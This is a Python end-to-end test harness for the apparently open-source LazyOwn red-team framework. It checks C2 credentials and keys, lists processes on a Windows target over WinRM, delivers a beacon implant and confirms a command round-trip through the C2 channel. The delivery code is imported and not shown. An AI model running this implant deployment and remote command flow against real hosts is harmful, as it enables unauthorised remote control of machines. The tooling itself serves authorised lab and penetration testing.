"""End-to-end beacon verification with a step-by-step evidence trail.

Runs the exact delivery path an operator cares about: live C2 credentials,
encrypted SQLite key history, Windows direct beacon delivery, check-in,
one command round-trip and process evidence. Every step returns its own
output so a failure is visible instead of being flattened into a boolean.
"""

from __future__ import annotations

import argparse
import base64
import json
import secrets
import ssl
import urllib.request
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from core.network import is_unspecified_bind

REPO_ROOT = Path(__file__).resolve().parent.parent
SESSIONS_DIR = REPO_ROOT / "sessions"
E2E_DIR = SESSIONS_DIR / "e2e"
DEFAULT_TARGET = "192.168.56.10"
DEFAULT_WAIT_S = 90.0


def _step(name: str, ok: bool, detail: str, output: str = "") -> dict[str, Any]:
    """Build one result row with a bounded output preview."""
    return {
        "step": name,
        "ok": bool(ok),
        "detail": detail,
        "output": str(output or "")[-4000:],
    }


def _payload() -> dict[str, Any]:
    """Load payload.json without failing the e2e."""
    try:
        from core.config import load_payload

        return load_payload() or {}
    except Exception:
        return {}


def _c2_base(payload: dict[str, Any]) -> str:
    """Resolve the live C2 base URL from the payload."""
    host = str(payload.get("c2_bind_address", "") or payload.get("lhost", "") or "127.0.0.1").strip()
    if is_unspecified_bind(host):
        host = "127.0.0.1"
    port = str(payload.get("c2_port", 4444) or 4444)
    return f"https://{host}:{port}"


def _c2_tls_verify(payload: dict[str, Any]) -> bool | str:
    """Resolve the C2 TLS trust anchor from the payload ``c2_tls_verify`` mode.

    Raises:
        RuntimeError: When verification is requested but no trust anchor is
            available. The e2e harness must not silently disable TLS checks.
    """
    mode = payload.get("c2_tls_verify", "auto")
    if mode is False:
        return False
    if mode is True:
        return True
    text = str(mode or "").strip()
    if text.lower() == "false":
        return False
    if text.lower() == "true":
        return True
    if text and text.lower() != "auto":
        candidate = Path(text).expanduser()
        if candidate.is_file():
            return str(candidate)
        raise RuntimeError(f"c2_tls_verify CA bundle not found: {text}")
    cert = REPO_ROOT / "cert.pem"
    if cert.is_file():
        return str(cert)
    raise RuntimeError("no cert.pem to pin and c2_tls_verify is not explicitly false")


def _c2_ssl_context(payload: dict[str, Any]) -> ssl.SSLContext:
    """Return a C2 TLS context that honours ``c2_tls_verify``."""
    verify = _c2_tls_verify(payload)
    context = ssl.create_default_context()
    if verify is False:
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
    elif verify is True:
        return context
    else:
        context.load_verify_locations(cafile=str(verify))
    return context


def _check_c2_auth(payload: dict[str, Any]) -> tuple[bool, str, str]:
    """Verify the live source credentials authenticate against the C2 API."""
    from modules.c2_credentials import read_credentials

    user, password = read_credentials(REPO_ROOT / ".c2_credentials.txt")
    if not user or not password:
        return False, "missing .c2_credentials.txt username/password", ""
    token = base64.b64encode(f"{user}:{password}".encode()).decode()
    request = urllib.request.Request(f"{_c2_base(payload)}/api/dashboard")
    request.add_header("Authorization", f"Basic {token}")
    context = _c2_ssl_context(payload)
    try:
        with urllib.request.urlopen(request, context=context, timeout=10) as response:  # noqa: S310  # nosec B310 - validated C2 URL
            return (
                response.status == 200,
                f"HTTP {response.status} for {user}",
                response.read(300).decode("utf-8", "replace"),
            )
    except Exception as exc:
        return False, f"auth request failed for {user}: {exc}", ""


def _check_keyring() -> tuple[bool, str, str]:
    """Verify the current key and the SQLite archive are readable."""
    from core.c2_keyring import candidate_keys, client_key

    key_path = SESSIONS_DIR / "key.aes"
    current = key_path.read_bytes() if key_path.is_file() else b""
    keys = candidate_keys(current, SESSIONS_DIR)
    pinned = client_key("lazyown_auto", SESSIONS_DIR)
    ok = len(current) == 32 and len(keys) >= 1 and pinned is not None
    output = f"current_key={'yes' if len(current) == 32 else 'no'} archived_candidates={len(keys)} lazyown_auto_pinned={'yes' if pinned else 'no'}"
    return ok, "encrypted SQLite key history is readable", output


def _check_lab_store() -> tuple[bool, str, str]:
    """Verify c2_lab no longer carries a competing credential pair."""
    path = SESSIONS_DIR / "c2_lab.json"
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except Exception as exc:
        return False, f"cannot read {path}: {exc}", ""
    leaked = [key for key in ("user", "password") if key in data]
    ok = not leaked and data.get("aes_hex")
    return ok, "c2_lab contains only AES/ports" if ok else f"c2_lab still carries {leaked}", json.dumps(data, indent=2)


def _winrm_tasklist(target: str, payload: dict[str, Any]) -> tuple[bool, str, str]:
    """Return the target's beacon task list through WinRM."""
    from modules.lazy_handoff import _resolve_handoff_credentials, _winrm_exec

    user, password = _resolve_handoff_credentials(payload, target)
    if not user or not password:
        return False, "no WinRM credentials in payload", ""
    ok, output = _winrm_exec(target, user, password, 'tasklist | findstr /i "beacon"', 45)
    return ok, "tasklist collected" if ok else "tasklist failed", output


def _beacon_config_matches() -> tuple[bool, str, str]:
    """Verify the staged beacon config embeds the live credentials."""
    from modules.c2_credentials import read_credentials

    path = SESSIONS_DIR / "implant_config_windows.json"
    user, password = read_credentials(REPO_ROOT / ".c2_credentials.txt")
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except Exception as exc:
        return False, f"cannot read staged config: {exc}", ""
    ok = data.get("name") == "lazyown_auto" and data.get("username") == user and data.get("password") == password
    output = f"name={data.get('name')} username={data.get('username')} url={data.get('url')}"
    return ok, "staged beacon config matches live credentials" if ok else "staged beacon config is stale", output


def _deploy(target: str, payload: dict[str, Any], wait_s: float, client_id: str = "") -> tuple[bool, str, str]:
    """Run the direct Windows beacon delivery and wait for a real check-in."""
    from modules.lazy_handoff import (
        _deploy_windows_beacon_only,
        _handoff_client_id,
        _wait_for_beacon_client,
    )

    client_id = client_id or _handoff_client_id(target)
    lines: list[str] = [f"[e2e] deployment client_id={client_id}"]
    launched = _deploy_windows_beacon_only(payload, lines.append, SESSIONS_DIR, target, client_id)
    if not launched:
        return False, "direct beacon delivery did not launch", "\n".join(lines)
    client = _wait_for_beacon_client(target, SESSIONS_DIR, payload, wait_s, lines.append, client_id)
    ok = bool(client)
    detail = f"client={client or '<none>'} check-in {'confirmed' if ok else 'missing'}"
    return ok, detail, "\n".join(lines)


def _round_trip(client_id: str, payload: dict[str, Any]) -> tuple[bool, str, str]:
    """Queue one unique command and verify the answer came back."""
    from modules.bof_delivery import BofDeliveryConfig, queue_to_beacon, wait_for_beacon

    command = f"echo E2E_{secrets.token_hex(6)}"
    if not queue_to_beacon(client_id, command, BofDeliveryConfig(), payload):
        return False, "C2 rejected the command queue request", command
    row = wait_for_beacon(client_id, timeout=60, config=BofDeliveryConfig(), payload=payload, command=command)
    if not row:
        return False, f"no answer for {command}", command
    output = str(row.get("output", ""))
    return output.strip() == command.split(" ", 1)[1], f"command={command} timestamp={row.get('timestamp')}", output


def run_e2e(
    target: str = DEFAULT_TARGET,
    wait_s: float = DEFAULT_WAIT_S,
    replace: bool = True,
) -> dict[str, Any]:
    """Execute the complete beacon e2e and return every step's output."""
    started = datetime.now(UTC).isoformat()
    payload = _payload()
    steps: list[dict[str, Any]] = []

    ok, detail, output = _check_c2_auth(payload)
    steps.append(_step("c2_auth", ok, detail, output))
    ok, detail, output = _check_lab_store()
    steps.append(_step("c2_lab_store", ok, detail, output))
    ok, detail, output = _check_keyring()
    steps.append(_step("keyring", ok, detail, output))
    ok, detail, output = _beacon_config_matches()
    steps.append(_step("staged_config", ok, detail, output))
    ok, detail, output = _winrm_tasklist(target, payload)
    steps.append(_step("remote_process_before", ok, detail, output))

    from modules.lazy_handoff import _handoff_client_id

    deployment_id = _handoff_client_id(target)
    if replace:
        ok, detail, output = _deploy(target, payload, wait_s, deployment_id)
        steps.append(_step("deploy_and_checkin", ok, detail, output))
    else:
        steps.append(_step("deploy_and_checkin", True, "replace=False; skipped", ""))

    client_id = deployment_id
    ok, detail, output = _round_trip(client_id, payload) if steps[-1]["ok"] else (False, "skipped: no check-in", "")
    steps.append(_step("command_round_trip", ok, detail, output))

    ok, detail, output = _winrm_tasklist(target, payload)
    steps.append(_step("remote_process_after", ok, detail, output))

    finished = datetime.now(UTC).isoformat()
    result = {
        "target": target,
        "started": started,
        "finished": finished,
        "ok": all(step["ok"] for step in steps),
        "steps": steps,
    }
    try:
        E2E_DIR.mkdir(parents=True, exist_ok=True)
        report = E2E_DIR / f"e2e_beacon_{datetime.now(UTC):%Y%m%d_%H%M%S}.json"
        report.write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
        result["report"] = str(report)
    except OSError as exc:
        result["report_error"] = str(exc)
    return result


def main() -> int:
    """Run the e2e from the command line and print JSON."""
    parser = argparse.ArgumentParser(description="LazyOwn beacon end-to-end verifier")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--wait", type=float, default=DEFAULT_WAIT_S)
    parser.add_argument("--no-replace", action="store_true")
    args = parser.parse_args()
    result = run_e2e(target=args.target, wait_s=args.wait, replace=not args.no_replace)
    print(json.dumps(result, indent=2))
    return 0 if result["ok"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
